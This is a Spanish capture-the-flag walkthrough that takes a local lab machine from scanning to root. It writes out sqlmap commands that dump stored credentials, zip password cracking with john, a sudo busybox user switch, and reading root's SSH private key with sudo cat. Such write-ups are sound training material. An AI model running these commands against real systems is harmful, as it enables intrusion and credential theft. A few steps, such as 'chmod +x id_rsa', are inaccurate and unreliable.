<img width="541" alt="image" src="https://github.com/user-attachments/assets/5f98328c-e306-445c-b892-0de3f91adcf8">

Comenzamos realizando un **nmap -p- --open -sS -sC -sV --min-rate 2000 -n -vvv -Pn 172.17.0.2**


<img width="474" alt="image" src="https://github.com/user-attachments/assets/b78a811f-c292-4758-b2d7-0b3baefabd51">


Después realizamos un **gobuster dir -u 172.17.0.2 -w /usr/share/wordlists/dirbuster/directory-list-2.3-medium.txt  -x php,txt,py,html,zip,md**


<img width="337" alt="image" src="https://github.com/user-attachments/assets/bdad000c-8abc-4a13-a489-b107019b33c7">


Tras ver **login.php** y el titulo de la máquina supongo que hay que hacer una **injeccion sql**, para ello hacemos **sqlmap -u http://172.17.0.2/login.php --forms --dbs --batch**


<img width="389" alt="image" src="https://github.com/user-attachments/assets/fc83f370-b657-4c6e-b758-2d52e8e1dc9b">


Donde descubrimos 5 bases de datos.


<img width="395" alt="image" src="https://github.com/user-attachments/assets/f890f352-5fff-4dc3-9d26-2acaac1d4dea">


Ahora entraremos en la **injectorss_db**, **sqlmap -u http://172.17.0.2/login.php --forms -D injectors_db --tables --batch**


<img width="147" alt="image" src="https://github.com/user-attachments/assets/0e7ff794-338b-4c90-b737-04c1c0788672">


Ahora veremos el contenido de esa tabla, **injectorss_db**, **sqlmap -u http://172.17.0.2/login.php --forms -D injectors_db -T users --columns --batch**


<img width="334" alt="image" src="https://github.com/user-attachments/assets/9cccaf36-6a9f-4b67-a1c3-9255ea3f713b">


ya solo nos queda que nos muestre el contenido de las columnas , **username** y **password**, **sqlmap -u http://172.17.0.2/login.php --forms -D injectors_db -T users -C username,password --dump --batch**


<img width="294" alt="image" src="https://github.com/user-attachments/assets/f2f98e20-471d-4216-83de-e23bbd90320d">


como observamos vemos un directorio con el nombre **no_mirar_este_directorio** lo cual nos lleva a poner esto en la URL.
**http:172.17.0.2/no_mirar_en_este_directorio**



<img width="368" alt="image" src="https://github.com/user-attachments/assets/962e178a-0942-46a4-908b-3b98b55c11c2">


Tras descargarlo e intentar descomprimirlo nos pide una contraseña


<img width="247" alt="image" src="https://github.com/user-attachments/assets/de58bd5b-31e7-4504-8188-75235c448b6a">


Lo cual nos lleva a usar **zip2john secret.zip > hash_zip** para descubrirla.


<img width="470" alt="image" src="https://github.com/user-attachments/assets/a9745761-89c0-42ef-83ce-1ad93f02a1c6">


Ahora usaremos **john hash_zip -w=/usr/share/wordlists/rockyou.txt**


<img width="397" alt="image" src="https://github.com/user-attachments/assets/9ffa7aab-3e4b-4793-aafc-9f2a59814491">


Descargamos el contenido del archivo **Unzip secret.zip** 


<img width="239" alt="image" src="https://github.com/user-attachments/assets/a3a22169-a0fa-4fef-a248-329ffbf42a55">


Descubriendo la pass del usuario **ralf**


<img width="362" alt="image" src="https://github.com/user-attachments/assets/e8aaeb2a-70db-43d4-9513-31fcdb63b35c">


Ahora nos queda usarla para entrar via **ssh**, **ssh ralf@172.17.0.2**


<img width="326" alt="image" src="https://github.com/user-attachments/assets/b6d59931-2a21-484b-bf09-9de75827df7d">


Ahora intentaremos escalar privilegios con **sudo -l**


<img width="427" alt="image" src="https://github.com/user-attachments/assets/3aa3b7e5-9a7f-4276-85eb-d4f6d79ba3d4">


Unicamente debemos de poner **sudo -u capa /usr/local/bin/busybox /nothing/sh**


<img width="143" alt="image" src="https://github.com/user-attachments/assets/f95b0a71-5dee-4bea-8155-27251b980c39">


Ahora somos usuarioo **capa** ahora debemos buscar la forma de subir privilegios



<img width="371" alt="image" src="https://github.com/user-attachments/assets/97cee1e3-29af-4cea-8e16-978e779d5d96">



Tras volver a poner **sudo -l** me indica que debo de escalar privilegios para ser **root** con el binario **cat**


<img width="149" alt="image" src="https://github.com/user-attachments/assets/6db39ae8-3ab7-43e0-a926-6de20ad23597">


Así que haremos lo siguiente **sudo /bin/cat /root/.ssh/id_rsa**



<img width="284" alt="image" src="https://github.com/user-attachments/assets/fff68768-1333-4b8e-ac84-38bd528cd9e7">


Esto ha generado un archivo **id_rsa** en el directorio del usuario, nos situamos en el directorio **cd /home/capa/**, con lo que solo nos queda darle permisos de ejecucion **chmod +x id_rsa**


<img width="187" alt="image" src="https://github.com/user-attachments/assets/ec7aee22-6aaa-456c-8250-1d17008a27c9">


Y ya solo nos queda hacer un **ssh root@localhost -i id_rsa**



<img width="364" alt="image" src="https://github.com/user-attachments/assets/268d73a5-3c4c-4d02-a57f-8cbbc26259cc">


























